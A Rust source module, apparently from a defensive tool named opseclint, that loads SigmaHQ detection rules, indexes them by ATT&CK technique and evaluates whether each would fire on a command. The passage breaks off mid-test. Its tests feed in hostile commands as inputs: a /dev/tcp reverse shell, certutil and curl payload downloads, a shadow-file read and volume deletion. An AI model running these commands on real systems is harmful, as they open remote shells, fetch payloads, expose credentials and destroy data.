//! Optional enrichment from a real SigmaHQ ruleset.
//!
//! Point opseclint at a checkout of <https://github.com/SigmaHQ/sigma> (or any
//! directory of Sigma-format YAML) with `--sigma <DIR>`. We index every rule by
//! the ATT&CK technique(s) in its `tags` together with its parsed detection
//! logic then attach the genuine rule title/UUID/level to any finding whose
//! technique matches, and evaluate whether each rule would actually fire on the
//! matched command (`fires` / `no-fire` / `indeterminate`). The same index
//! powers coverage-gap analysis.
//!
//! The ruleset is read at runtime and never bundled, so the binary stays
//! self-contained and no detection-rule licensing is redistributed.

use std::collections::hash_map::DefaultHasher;
use std::collections::{HashMap, HashSet};
use std::hash::{Hash, Hasher};
use std::path::{Path, PathBuf};
use std::time::UNIX_EPOCH;

use serde::{Deserialize, Serialize};

use crate::kb::Platform;
use crate::matcher::EventClass;
use crate::model::{Detection, Report};

/// Maximum real Sigma rules to attach per finding, to keep output readable.
/// A presentation limit only — see `rules_for` vs `candidate_rules`.
const MAX_RULES_PER_FINDING: usize = 5;

/// Bump when the cached rule shape changes, to invalidate stale cache files.
// 3: SigmaRule gained `category` (logsource), so v2 caches lack it.
// 4: a field match is cached as its source key plus raw values and re-lowered
//    on load, so v3 caches carry the old expanded shape.
// 5: `Search::Keywords` gained the `|all` flag and so is cached as a struct
//    variant; a v4 cache holds the old tuple shape.
// 6: technique keys are canonicalized through `attack::canonical`, so a v5
//    cache can still hold rules under revoked ids.
const CACHE_VERSION: u32 = 6;

/// A resolved Sigma rule: metadata plus its parsed detection logic (when the
/// rule could be lowered for evaluation).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SigmaRule {
    /// The rule's UUID, as declared in its `id:` field.
    pub id: String,
    /// The rule's human-readable `title:`.
    pub title: String,
    /// The rule's declared `level:` (`informational` … `critical`), lowercase
    /// as written. Used to rank rules when a technique has more of them than a
    /// report should show.
    pub level: String,
    /// `logsource.category`, empty when the rule does not declare one.
    #[serde(default)]
    pub category: String,
    /// The parsed detection logic, when the rule could be lowered for
    /// evaluation. `None` means the rule was indexed for its metadata but its
    /// `detection:`/`condition:` could not be reduced to something evaluable —
    /// so it can be reported, but never produce a verdict.
    #[serde(default)]
    pub rule: Option<crate::sigma_eval::DetectionRule>,
}

impl SigmaRule {
    /// Whether this rule could ever fire on a **process-execution** event.
    ///
    /// opseclint synthesizes a process-creation event from a command line, so a
    /// rule whose logsource declares a different event class — `ps_script`,
    /// `file_event`, `registry_set`, `proxy` — can never match it, no matter
    /// what the evaluator implements. Counting those as `INDETERMINATE`
    /// conflates "I might answer this given more data" with "this question was
    /// never addressed to me", and the second is not an abstention at all.
    ///
    /// Deliberately conservative: only an *explicit* non-process category
    /// disqualifies a rule. A rule with no category (740 of them upstream,
    /// including the auditd service rules whose records include `EXECVE`) is
    /// still evaluated, because we cannot show it is inapplicable.
    ///
    /// Note this is about the event *class*, not about fields. A
    /// `process_creation` rule keyed on `Hashes` or `Description` stays
    /// evaluable and correctly reads indeterminate — Sysmon Event ID 1 carries
    /// those, so richer telemetry really could resolve it.
    pub fn applies_to_process_execution(&self) -> bool {
        self.category.is_empty() || self.category.eq_ignore_ascii_case("process_creation")
    }

    /// Whether this rule asks about the same kind of record a knowledge-base
    /// entry's `event` axis describes — the non-execution counterpart of
    /// [`applies_to_process_execution`].
    ///
    /// A `file_event` rule cannot fire on a synthesized command line, but it can
    /// fire on the synthetic *file* record an entry's `event` axis derives (see
    /// `Matcher::representative_event`). Which of the two it is depends entirely
    /// on the entry, so the class has to be passed in.
    ///
    /// Deliberately an exact category match rather than "the entry has an event
    /// axis": a `registry_set` rule must never be answered with a file record.
    /// A rule with no category stays in the process bucket — `sigma_category`
    /// never yields the empty string — so the two predicates can never both
    /// claim the same rule.
    ///
    /// [`applies_to_process_execution`]: SigmaRule::applies_to_process_execution
    pub fn applies_to_event_class(&self, class: EventClass) -> bool {
        self.category.eq_ignore_ascii_case(class.sigma_category())
    }
}

/// On-disk cache of a parsed ruleset, keyed by a fingerprint of the directory.
#[derive(Serialize, Deserialize)]
struct SigmaCache {
    #[serde(default)]
    version: u32,
    product: String,
    fingerprint: u64,
    files_scanned: usize,
    rules_indexed: usize,
    by_technique: HashMap<String, Vec<SigmaRule>>,
}

/// Technique-id -> matching Sigma rules.
#[derive(Debug, Default)]
pub struct SigmaIndex {
    by_technique: HashMap<String, Vec<SigmaRule>>,
    /// How many YAML files were read while building this index, including ones
    /// that yielded no usable rule.
    pub files_scanned: usize,
    /// How many rules were indexed. Lower than `files_scanned` — rules without
    /// an ATT&CK tag, or for another platform, are read and set aside.
    pub rules_indexed: usize,
}

fn level_rank(level: &str) -> u8 {
    match level.to_lowercase().as_str() {
        "critical" => 4,
        "high" => 3,
        "medium" => 2,
        "low" => 1,
        _ => 0,
    }
}

/// Turn a Sigma tag like `attack.t1003.008` into a technique id `T1003.008`.
/// Returns `None` for non-technique tags (tactics, groups, software, etc.).
///
/// A revoked id comes back as its replacement, so a ruleset tagged before
/// ATT&CK v19 (`attack.t1070.002`) and one tagged after (`attack.t1685.006`)
/// both index under the id the knowledge base uses.
pub(crate) fn technique_from_tag(tag: &str) -> Option<String> {
    let rest = tag.strip_prefix("attack.")?;
    // Must look like t<digits>[.<digits>].
    if !rest.chars().next()?.eq_ignore_ascii_case(&'t') {
        return None;
    }
    let body = &rest[1..];
    if body.is_empty() || !body.chars().all(|c| c.is_ascii_digit() || c == '.') {
        return None;
    }
    Some(crate::attack::canonical(&format!("T{body}")))
}

impl SigmaIndex {
    /// Recursively load every `.yml`/`.yaml` Sigma rule under `dir`. Rules whose
    /// logsource product is set to something other than `product` are skipped,
    /// to keep matches relevant to the target platform. `product` is e.g.
    /// `"linux"` or `"windows"`. Unparseable files are ignored.
    pub fn load_dir(dir: &Path, product: &str) -> std::io::Result<SigmaIndex> {
        let mut index = SigmaIndex::default();
        let mut stack = vec![dir.to_path_buf()];
        while let Some(path) = stack.pop() {
            for entry in std::fs::read_dir(&path)? {
                let entry = entry?;
                let p = entry.path();
                if p.is_dir() {
                    stack.push(p);
                    continue;
                }
                let is_yaml = matches!(
                    p.extension().and_then(|e| e.to_str()),
                    Some("yml") | Some("yaml")
                );
                if !is_yaml {
                    continue;
                }
                index.files_scanned += 1;
                if let Ok(content) = std::fs::read_to_string(&p) {
                    index.ingest_file(&content, product);
                }
            }
        }
        Ok(index)
    }

    /// Index every platform-relevant rule in one Sigma file, which may hold
    /// several YAML documents. Splitting the file is `sigma_eval`'s job — YAML
    /// does not reach this module.
    fn ingest_file(&mut self, content: &str, product: &str) {
        for doc in crate::sigma_eval::parse_documents(content, product) {
            let mut indexed_any = false;
            for tag in &doc.tags {
                if let Some(tech) = technique_from_tag(tag) {
                    self.by_technique.entry(tech).or_default().push(SigmaRule {
                        id: doc.id.clone(),
                        title: doc.title.clone(),
                        level: doc.level.clone(),
                        category: doc.category.clone(),
                        rule: doc.rule.clone(),
                    });
                    indexed_any = true;
                }
            }
            if indexed_any {
                self.rules_indexed += 1;
            }
        }
    }

    /// Every Sigma rule matching any of the given technique ids, deduplicated
    /// by rule id and ranked by severity then title. The complete candidate
    /// set — what any verdict must be drawn from.
    pub fn candidate_rules(&self, technique_ids: &[String]) -> Vec<SigmaRule> {
        let mut out: Vec<SigmaRule> = Vec::new();
        // Dedup through a set rather than rescanning `out`: the candidate set is
        // no longer bounded by the display cap, and a broadly-tagged technique
        // like T1059.001 carries ~180 rules upstream.
        let mut seen: HashSet<&str> = HashSet::new();
        for tid in technique_ids {
            // Keys were canonicalized at ingest, so a caller's id must be too:
            // otherwise a revoked id (`T1070.002`) finds nothing although the
            // rules tagged with it are right there under `T1685.006`.
            if let Some(rules) = self.by_technique.get(&crate::attack::canonical(tid)) {
                for r in rules {
                    if seen.insert(r.id.as_str()) {
                        out.push(r.clone());
                    }
                }
            }
        }
        out.sort_by(|a, b| {
            level_rank(&b.level)
                .cmp(&level_rank(&a.level))
                .then(a.title.cmp(&b.title))
        });
        out
    }

    /// The same candidates, truncated for display *without* asking them
    /// anything: a widely-tagged technique can carry dozens of rules, and
    /// attaching them all to one finding drowns the report.
    ///
    /// Never derive a verdict from this, and prefer it only where there are no
    /// verdicts to rank by. The cut is by severity then *title*, so the one
    /// rule that would fire can sort past the cap on nothing but its first
    /// letter — which is exactly how T1490's `Shadow Copies Deletion Using
    /// Operating Systems Utilities` sat unseen behind four rules beginning A,
    /// B, C and D. Verification, coverage analysis and [`enrich`] all evaluate
    /// [`candidate_rules`](Self::candidate_rules) in full instead, and
    /// `enrich` cuts to the same cap only once the answers are in.
    pub fn rules_for(&self, technique_ids: &[String]) -> Vec<SigmaRule> {
        let mut out = self.candidate_rules(technique_ids);
        out.truncate(MAX_RULES_PER_FINDING);
        out
    }

    fn from_cache(cache: SigmaCache) -> SigmaIndex {
        SigmaIndex {
            by_technique: cache.by_technique,
            files_scanned: cache.files_scanned,
            rules_indexed: cache.rules_indexed,
        }
    }
}

fn is_yaml(path: &Path) -> bool {
    matches!(
        path.extension().and_then(|e| e.to_str()),
        Some("yml") | Some("yaml")
    )
}

/// A cheap fingerprint of the ruleset directory: the sorted set of
/// (path, size, mtime) over its YAML files, plus the product. Stat-walking the
/// tree is far cheaper than parsing every rule, so this validates a cache fast.
fn fingerprint(dir: &Path, product: &str) -> std::io::Result<u64> {
    let mut items: Vec<(String, u64, u64)> = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(p) = stack.pop() {
        for entry in std::fs::read_dir(&p)? {
            let entry = entry?;
            let path = entry.path();
            if path.is_dir() {
                stack.push(path);
                continue;
            }
            if !is_yaml(&path) {
                continue;
            }
            let md = entry.metadata()?;
            let mtime = md
                .modified()
                .ok()
                .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
                .map(|d| d.as_secs())
                .unwrap_or(0);
            items.push((path.to_string_lossy().into_owned(), md.len(), mtime));
        }
    }
    items.sort();

    let mut hasher = DefaultHasher::new();
    product.hash(&mut hasher);
    items.len().hash(&mut hasher);
    for item in &items {
        item.hash(&mut hasher);
    }
    Ok(hasher.finish())
}

/// Base directory for cache files: `$OPSECLINT_CACHE_DIR` or the system temp dir.
fn cache_dir() -> PathBuf {
    std::env::var_os("OPSECLINT_CACHE_DIR")
        .map(PathBuf::from)
        .unwrap_or_else(std::env::temp_dir)
}

fn cache_path(dir: &Path, product: &str) -> PathBuf {
    let abs = std::fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
    let mut h = DefaultHasher::new();
    abs.to_string_lossy().hash(&mut h);
    product.hash(&mut h);
    cache_dir().join(format!("opseclint-sigma-{:016x}.json", h.finish()))
}

/// Load a Sigma index for `dir`/`product`, using an on-disk cache when
/// `use_cache` is set. Returns `(index, from_cache)`. Cache reads/writes are
/// best-effort: any cache error falls back to a fresh parse and never fails the
/// run. The cache is invalidated automatically when the ruleset changes (its
/// fingerprint no longer matches).
pub fn load_cached(
    dir: &Path,
    product: &str,
    use_cache: bool,
) -> std::io::Result<(SigmaIndex, bool)> {
    let path = use_cache.then(|| cache_path(dir, product));
    load_with_cache(dir, product, path.as_deref())
}

fn load_with_cache(
    dir: &Path,
    product: &str,
    cache_path: Option<&Path>,
) -> std::io::Result<(SigmaIndex, bool)> {
    let Some(path) = cache_path else {
        return Ok((SigmaIndex::load_dir(dir, product)?, false));
    };

    let fp = fingerprint(dir, product)?;
    if let Ok(content) = std::fs::read_to_string(path)
        && let Ok(cache) = serde_json::from_str::<SigmaCache>(&content)
        && cache.version == CACHE_VERSION
        && cache.product == product
        && cache.fingerprint == fp
    {
        return Ok((SigmaIndex::from_cache(cache), true));
    }

    let index = SigmaIndex::load_dir(dir, product)?;
    let cache = SigmaCache {
        version: CACHE_VERSION,
        product: product.to_string(),
        fingerprint: fp,
        files_scanned: index.files_scanned,
        rules_indexed: index.rules_indexed,
        by_technique: index.by_technique.clone(),
    };
    if let Ok(json) = serde_json::to_string(&cache) {
        let _ = std::fs::write(path, json); // best-effort
    }
    Ok((index, false))
}

/// Replace each finding's representative detections with real Sigma rules where
/// the technique matches, annotating each with whether the rule would actually
/// fire on the matched command. Findings with no match keep their seed
/// detections. Returns the number of findings that were enriched.
///
/// The whole candidate set is evaluated and only then cut to
/// `MAX_RULES_PER_FINDING`, because the two orderings disagree about what
/// matters. [`candidate_rules`](SigmaIndex::candidate_rules) ranks by severity
/// then title, which is the best guess available before anything is asked; once
/// the rules have answered, a `low` rule that fires is worth more than five
/// `medium` ones that do not. Cutting first hid exactly that: T1033 carries six
/// Linux rules — five ESXi ones at `medium`, and `System Owner or User
/// Discovery - Linux` at `low` — so a `whoami` finding showed five refusals and
/// dropped the only rule with anything to say about it.
pub fn enrich(report: &mut Report, index: &SigmaIndex, platform: Platform) -> usize {
    let mut enriched = 0;
    for f in &mut report.findings {
        let tids: Vec<String> = f.techniques.iter().map(|t| t.id.clone()).collect();
        let candidates = index.candidate_rules(&tids);
        if candidates.is_empty() {
            continue;
        }
        let mut ranked: Vec<(u8, Detection)> = candidates
            .into_iter()
            .map(|r| {
                let verdict = match (&r.rule, &f.matched_command) {
                    // When the finding came from real telemetry, evaluate the
                    // rule against the recorded event — so a rule keyed on a
                    // field a command line can't supply resolves instead of
                    // reading indeterminate.
                    (Some(dr), Some(cmd)) => {
                        let v = match &f.observed_event {
                            Some(ev) => crate::sigma_eval::evaluate_observed(dr, cmd, platform, ev),
                            None => crate::sigma_eval::evaluate(dr, cmd, platform),
                        };
                        Some(v)
                    }
                    _ => None,
                };
                (
                    verdict_rank(verdict.as_ref()),
                    Detection {
                        source: "Sigma".to_string(),
                        rule: format!("{} ({})", r.title, r.id),
                        confidence: r.level,
                        verdict: verdict.as_ref().map(verdict_label),
                    },
                )
            })
            .collect();
        // Stable, so rules that answered alike keep the severity-then-title
        // order `candidate_rules` established. A finding with no matched command
        // has no verdicts to rank by, and comes out in exactly that order.
        ranked.sort_by_key(|(rank, _)| *rank);
        f.detections = ranked
            .into_iter()
            .take(MAX_RULES_PER_FINDING)
            .map(|(_, d)| d)
            .collect();
        enriched += 1;
    }
    enriched
}

/// Display order for a verdict: what the rule had to say, most to least.
///
/// A rule that fires is the answer the reader came for. An abstention is worth
/// seeing next — it names a field that, supplied, would settle the question.
/// A refusal is real information but the least urgent of the three, and it is
/// what the cap should drop first. A rule that was never asked — the finding
/// has no matched command, or the rule would not lower to logic — ranks with
/// the abstentions, since "no answer" is what both amount to.
fn verdict_rank(v: Option<&crate::sigma_eval::Verdict>) -> u8 {
    use crate::sigma_eval::Outcome;
    match v.map(|v| v.outcome) {
        Some(Outcome::Fires) => 0,
        Some(Outcome::Indeterminate) | None => 1,
        Some(Outcome::NoFire) => 2,
    }
}

/// A short verdict label for a detection line.
fn verdict_label(v: &crate::sigma_eval::Verdict) -> String {
    use crate::sigma_eval::Outcome;
    match v.outcome {
        Outcome::Fires => "fires".to_string(),
        Outcome::NoFire => "no-fire".to_string(),
        Outcome::Indeterminate if !v.missing_fields.is_empty() => {
            format!("indeterminate (needs {})", v.missing_fields.join(", "))
        }
        // Nothing is missing, so what is left to explain the abstention is a
        // field that *is* present but synthesized only as far as its final path
        // segment. Reported only in that case: `Image` is partial on every
        // synthesized event, so naming it alongside a genuinely absent field
        // would add a clause to almost every abstention and point at the wrong
        // one. An abstention that names nothing at all is the single thing this
        // label exists to prevent.
        Outcome::Indeterminate if !v.partial_fields.is_empty() => {
            let needs: Vec<String> = v
                .partial_fields
                .iter()
                .map(|f| format!("a full path for {f}"))
                .collect();
            format!("indeterminate (needs {})", needs.join(", "))
        }
        Outcome::Indeterminate => "indeterminate".to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{analyzer, kb};
    use std::path::PathBuf;

    fn fixtures() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/sigma")
    }

    /// Rules exercising the value-transform and match-op modifiers. Kept out of
    /// `fixtures()` because three test modules load that directory and assert
    /// on rule counts per technique.
    fn modifier_fixtures() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/sigma-modifiers")
    }

    /// The exact shape of `fixtures()` when loaded for linux, asserted rather
    /// than floored.
    ///
    /// Six files are read. Five are linux: `lnx_crowded_technique.yml` holds
    /// **six** `---`-separated documents, and four more hold one apiece, for
    /// ten indexed rules. The sixth declares `product: windows`, so it is read
    /// and counted in `files_scanned` but filtered out before indexing.
    ///
    /// The ten is the load-bearing number. A YAML parser that got stricter
    /// about anything upstream does — anchors, merge keys, duplicate keys, tabs
    /// — would not error, because `parse_documents` skips a document it cannot
    /// read. It would quietly index four rules instead of ten, and every
    /// downstream count would shrink with it. A floor of `>= 2` passes that
    /// happily; this does not.
    fn assert_fixture_counts(index: &SigmaIndex) {
        assert_eq!(
            index.files_scanned, 6,
            "every fixture file should be read, including the filtered windows one"
        );
        assert_eq!(
            index.rules_indexed, 10,
            "6 documents from the multi-document fixture + 4 single-document linux files"
        );
    }

    /// Verdicts for every candidate rule on a technique, keyed by rule title.
    fn verdicts_for(
        index: &SigmaIndex,
        technique: &str,
        command: &str,
    ) -> Vec<(String, crate::sigma_eval::Verdict)> {
        let cmd = crate::parser::parse_line(command)
            .into_iter()
            .next()
            .expect("a command");
        index
            .candidate_rules(&[technique.to_string()])
            .into_iter()
            .map(|r| {
                let dr = r.rule.as_ref().expect("rule lowers to detection logic");
                let v = crate::sigma_eval::evaluate(dr, &cmd, kb::Platform::LinuxAuditd);
                (r.title.clone(), v)
            })
            .collect()
    }

    #[test]
    fn modifier_rules_resolve_through_the_full_index() {
        use crate::sigma_eval::Outcome;
        let index = SigmaIndex::load_dir(&modifier_fixtures(), "linux").expect("fixtures load");
        assert_eq!(index.rules_indexed, 3);

        let shadow = verdicts_for(&index, "T1003.008", "cat /etc/shadow");
        assert_eq!(shadow.len(), 2, "both shadow rules are candidates");
        for (title, v) in &shadow {
            if title.contains("Lookbehind") {
                // The pattern is real, we just cannot compile it. Saying
                // NO-FIRE here would be a claim about the rule we cannot make.
                assert_eq!(v.outcome, Outcome::Indeterminate, "{title}");
                assert_eq!(v.blocking_modifiers, vec!["re".to_string()], "{title}");
            } else {
                assert_eq!(v.outcome, Outcome::Fires, "{title}");
            }
        }

        // windash, through the index rather than the evaluator alone.
        let grep = verdicts_for(&index, "T1552.001", "grep /r password /home");
        assert_eq!(grep.len(), 1);
        assert_eq!(grep[0].1.outcome, Outcome::Fires);
        let grep = verdicts_for(&index, "T1552.001", "grep -q password /home");
        assert_eq!(grep[0].1.outcome, Outcome::NoFire);
    }

    #[test]
    fn a_modifier_rule_survives_the_cache_round_trip() {
        use crate::sigma_eval::Outcome;
        // The cache stores a field match as its source key plus raw values and
        // re-lowers it on load, so this is the only place the lowering is
        // reconstructed rather than parsed — including the regex compile and
        // its failure path.
        let cache = std::env::temp_dir().join("opseclint-test-cache-modifiers.json");
        let _ = std::fs::remove_file(&cache);

        let (_, from_cache) =
            load_with_cache(&modifier_fixtures(), "linux", Some(&cache)).expect("fresh load");
        assert!(!from_cache, "first load should parse");

        let (cached, from_cache) =
            load_with_cache(&modifier_fixtures(), "linux", Some(&cache)).expect("cached load");
        assert!(from_cache, "second load should hit the cache");

        for (title, v) in verdicts_for(&cached, "T1003.008", "cat /etc/shadow") {
            if title.contains("Lookbehind") {
                assert_eq!(v.outcome, Outcome::Indeterminate, "{title} from cache");
                assert_eq!(v.blocking_modifiers, vec!["re".to_string()], "{title}");
            } else {
                assert_eq!(v.outcome, Outcome::Fires, "{title} from cache");
            }
        }
        let grep = verdicts_for(&cached, "T1552.001", "grep /r password /home");
        assert_eq!(grep[0].1.outcome, Outcome::Fires, "windash from cache");

        let _ = std::fs::remove_file(&cache);
    }

    #[test]
    fn technique_tag_parsing() {
        assert_eq!(
            technique_from_tag("attack.t1003.008").as_deref(),
            Some("T1003.008")
        );
        assert_eq!(technique_from_tag("attack.t1059").as_deref(), Some("T1059"));
        assert_eq!(technique_from_tag("attack.credential_access"), None);
        assert_eq!(technique_from_tag("attack.g0016"), None);
        // Revoked ids index under their replacement.
        assert_eq!(
            technique_from_tag("attack.t1070.002").as_deref(),
            Some("T1685.006")
        );
    }

    #[test]
    fn indexes_and_enriches_from_fixtures() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        assert_fixture_counts(&index);

        let kb = kb::load(kb::Platform::LinuxAuditd).unwrap();
        let mut report = analyzer::analyze("cat /etc/shadow", &kb);
        let n = enrich(&mut report, &index, kb::Platform::LinuxAuditd);
        assert!(n >= 1);

        let shadow = report
            .findings
            .iter()
            .find(|f| f.rule_id == "shadow-read")
            .unwrap();
        // The seed reference is replaced by the real fixture rule + its UUID.
        assert!(
            shadow
                .detections
                .iter()
                .any(|d| d.rule.contains("11111111-1111-1111-1111-111111111111"))
        );
    }

    #[test]
    fn enrichment_carries_a_verdict() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        let kb = kb::load(kb::Platform::LinuxAuditd).unwrap();
        // The /dev/tcp fixture rule (CommandLine contains /dev/tcp/) fires.
        let mut report = analyzer::analyze("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", &kb);
        enrich(&mut report, &index, kb::Platform::LinuxAuditd);
        let f = report
            .findings
            .iter()
            .find(|f| f.rule_id == "reverse-shell-devtcp")
            .unwrap();
        assert!(
            f.detections
                .iter()
                .any(|d| d.verdict.as_deref() == Some("fires")),
            "expected a firing verdict on the enriched detection"
        );
    }

    #[test]
    fn real_event_fields_resolve_a_parent_keyed_verdict() {
        // A rule keyed on ParentImage (a field a command line can't supply) is
        // indeterminate in predictive mode but fires when the same finding
        // carries the real recorded event that names the Office parent.
        let dir =
            PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures/sigma-observed");
        let index = SigmaIndex::load_dir(&dir, "windows").expect("fixtures load");
        let kb = kb::load(kb::Platform::WindowsSysmon).unwrap();
        let verdict_for = |report: &Report| -> Option<String> {
            report
                .findings
                .iter()
                .find(|f| f.rule_id == "certutil-download")
                .and_then(|f| f.detections.iter().find_map(|d| d.verdict.clone()))
        };

        // Observed: the recorded event names WINWORD.EXE as the parent → fires.
        let ev = r#"{"EventID":1,
            "Image":"C:\\Windows\\System32\\certutil.exe",
            "CommandLine":"certutil.exe -urlcache -f http://192.0.2.10/a.exe a.exe",
            "ParentImage":"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"}"#;
        let ingest = crate::telemetry::parse(ev, crate::telemetry::Format::Sysmon).unwrap();
        let mut observed = analyzer::analyze_telemetry(&ingest, &kb);
        enrich(&mut observed, &index, kb::Platform::WindowsSysmon);
        assert_eq!(verdict_for(&observed).as_deref(), Some("fires"));

        // Predictive: the same command line alone can't supply ParentImage →
        // indeterminate, naming the field it needs.
        let mut predicted = analyzer::analyze(
            "certutil.exe -urlcache -f http://192.0.2.10/a.exe a.exe",
            &kb,
        );
        enrich(&mut predicted, &index, kb::Platform::WindowsSysmon);
        assert_eq!(
            verdict_for(&predicted).as_deref(),
            Some("indeterminate (needs ParentImage)")
        );
    }

    #[test]
    fn esf_parent_image_resolves_a_macos_parent_keyed_verdict() {
        // ESF supplies a real ParentImage from the calling process, so a macOS
        // rule keyed on the osascript parent fires on the ingested exec event
        // where predictive analysis of the same command line is indeterminate.
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../tests/fixtures/sigma-observed-macos");
        let index = SigmaIndex::load_dir(&dir, "macos").expect("fixtures load");
        let kb = kb::load(kb::Platform::MacosEs).unwrap();
        let verdict_for = |report: &Report| -> Option<String> {
            report
                .findings
                .iter()
                .find(|f| f.rule_id == "curl")
                .and_then(|f| f.detections.iter().find_map(|d| d.verdict.clone()))
        };

        let ev = r#"{"event":{"exec":{"target":{"executable":{"path":"/usr/bin/curl"}},
            "args":["curl","-s","-O","http://192.0.2.10/payload"]}},
            "process":{"executable":{"path":"/usr/bin/osascript"}}}"#;
        let ingest = crate::telemetry::parse(ev, crate::telemetry::Format::Esf).unwrap();
        let mut observed = analyzer::analyze_telemetry(&ingest, &kb);
        enrich(&mut observed, &index, kb::Platform::MacosEs);
        assert_eq!(verdict_for(&observed).as_deref(), Some("fires"));

        let mut predicted = analyzer::analyze("curl -s -O http://192.0.2.10/payload", &kb);
        enrich(&mut predicted, &index, kb::Platform::MacosEs);
        assert_eq!(
            verdict_for(&predicted).as_deref(),
            Some("indeterminate (needs ParentImage)")
        );
    }

    #[test]
    fn esf_signing_field_resolves_a_macos_platform_binary_verdict() {
        // is_platform_binary is a code-signing fact only a real ESF event carries;
        // a rule keyed on it fires on ingested telemetry (a curl-named third-party
        // binary) where predictive analysis of the command line is indeterminate.
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../tests/fixtures/sigma-observed-macos-signing");
        let index = SigmaIndex::load_dir(&dir, "macos").expect("fixtures load");
        let kb = kb::load(kb::Platform::MacosEs).unwrap();
        let verdict_for = |report: &Report| -> Option<String> {
            report
                .findings
                .iter()
                .find(|f| f.rule_id == "curl")
                .and_then(|f| f.detections.iter().find_map(|d| d.verdict.clone()))
        };

        let ev = r#"{"event":{"exec":{"target":{"executable":{"path":"/tmp/curl"},
            "is_platform_binary":false},"args":["curl","-O","http://192.0.2.10/payload"]}},
            "process":{"executable":{"path":"/bin/zsh"}}}"#;
        let ingest = crate::telemetry::parse(ev, crate::telemetry::Format::Esf).unwrap();
        let mut observed = analyzer::analyze_telemetry(&ingest, &kb);
        enrich(&mut observed, &index, kb::Platform::MacosEs);
        assert_eq!(verdict_for(&observed).as_deref(), Some("fires"));

        let mut predicted = analyzer::analyze("curl -O http://192.0.2.10/payload", &kb);
        enrich(&mut predicted, &index, kb::Platform::MacosEs);
        assert_eq!(
            verdict_for(&predicted).as_deref(),
            Some("indeterminate (needs is_platform_binary)")
        );
    }

    /// `rules_for` is a display helper and `candidate_rules` is the source of
    /// truth. The crowded-technique fixture has six same-level rules, so the
    /// ranking falls back to title and the sixth is the one that would fire.
    #[test]
    fn the_display_cap_hides_a_rule_the_candidate_set_keeps() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        let tids = vec!["T1490".to_string()];

        let all = index.candidate_rules(&tids);
        assert_eq!(all.len(), 6, "every rule for the technique is a candidate");
        assert!(all.iter().any(|r| r.title == "Zebra Snapshot Deletion"));

        let shown = index.rules_for(&tids);
        assert_eq!(shown.len(), MAX_RULES_PER_FINDING);
        assert!(
            !shown.iter().any(|r| r.title == "Zebra Snapshot Deletion"),
            "the firing rule sorts last on title and falls off the display cap"
        );
    }

    /// A revoked id and its replacement are the same question, whichever one
    /// the rules were tagged with and whichever one the caller asks.
    #[test]
    fn revoked_and_current_ids_retrieve_the_same_candidates() {
        let mut index = SigmaIndex::default();
        index.ingest_file(
            "title: Old Tag\nid: 00000000-0000-4000-8000-000000000001\nlevel: high\n\
             tags:\n  - attack.t1070.002\nlogsource:\n  product: linux\n  category: process_creation\n\
             detection:\n  selection:\n    CommandLine|contains: '/var/log'\n  condition: selection\n",
            "linux",
        );
        let old = index.candidate_rules(&["T1070.002".to_string()]);
        let new = index.candidate_rules(&["T1685.006".to_string()]);
        assert_eq!(old.len(), 1);
        assert_eq!(
            old.iter().map(|r| &r.id).collect::<Vec<_>>(),
            new.iter().map(|r| &r.id).collect::<Vec<_>>()
        );
    }

    /// The other half of the story above: `enrich` asks first, so the rule the
    /// display cap used to drop is the one it now leads with.
    #[test]
    fn enrichment_shows_the_rule_that_fires_over_five_that_do_not() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        let command = "lvremove --force /dev/vg0/data";
        let mut report = Report {
            platform: "linux-auditd".into(),
            note: String::new(),
            findings: vec![crate::model::Finding {
                line: 1,
                source: command.into(),
                rule_id: "lvremove".into(),
                description: "Logical volume removal".into(),
                techniques: vec![crate::model::Technique {
                    id: "T1490".into(),
                    name: "Inhibit System Recovery".into(),
                }],
                telemetry: vec![],
                detections: vec![],
                edr: vec![],
                observed_side_effects: vec![],
                noise: 60,
                severity: crate::model::Severity::from_noise(60),
                matched_command: crate::parser::parse_line(command).into_iter().next(),
                observed_event: None,
            }],
            max_noise: 60,
            lines_analyzed: 1,
        };

        assert_eq!(enrich(&mut report, &index, kb::Platform::LinuxAuditd), 1);
        let shown = &report.findings[0].detections;
        assert_eq!(shown.len(), MAX_RULES_PER_FINDING);
        assert!(
            shown[0].rule.starts_with("Zebra Snapshot Deletion"),
            "the one firing rule leads, not the five refusals: {:?}",
            shown.iter().map(|d| &d.rule).collect::<Vec<_>>()
        );
        assert_eq!(shown[0].verdict.as_deref(), Some("fires"));
        assert!(
            shown[1..]
                .iter()
                .all(|d| d.verdict.as_deref() == Some("no-fire")),
            "the decoys keep their severity-then-title order behind it"
        );
    }

    /// With nothing to rank by, the order is the one `candidate_rules`
    /// established — a finding carrying no command must not be reshuffled.
    #[test]
    fn enrichment_without_a_command_keeps_the_severity_order() {
        let index = SigmaIndex::load_dir(&fixtures(), "linux").expect("fixtures load");
        let mut report = Report {
            platform: "linux-auditd".into(),
            note: String::new(),
            findings: vec![crate::model::Finding {
                line: 1,
                source: "lvremove --force".into(),
                rule_id: "lvremove".into(),
                description: "Logical volume removal".into(),
                techniques: vec![crate::model::Technique {
                    id: "T1490".into(),
                    name: "Inhibit System Recovery".into(),
                }],
                telemetry: vec![],
                detections: vec![],
                edr: vec![],
                observed_side_effects: vec![],
                noise: 60,
                severity: crate::model::Severity::from_noise(60),
                matched_command: None,
                observed_event: None,
            }],
            max_noise: 60,
            lines_analyzed: 1,
        };

        enrich(&mut report, &index, kb::Platform::LinuxAuditd);
        let shown: Vec<&str> = report.findings[0]
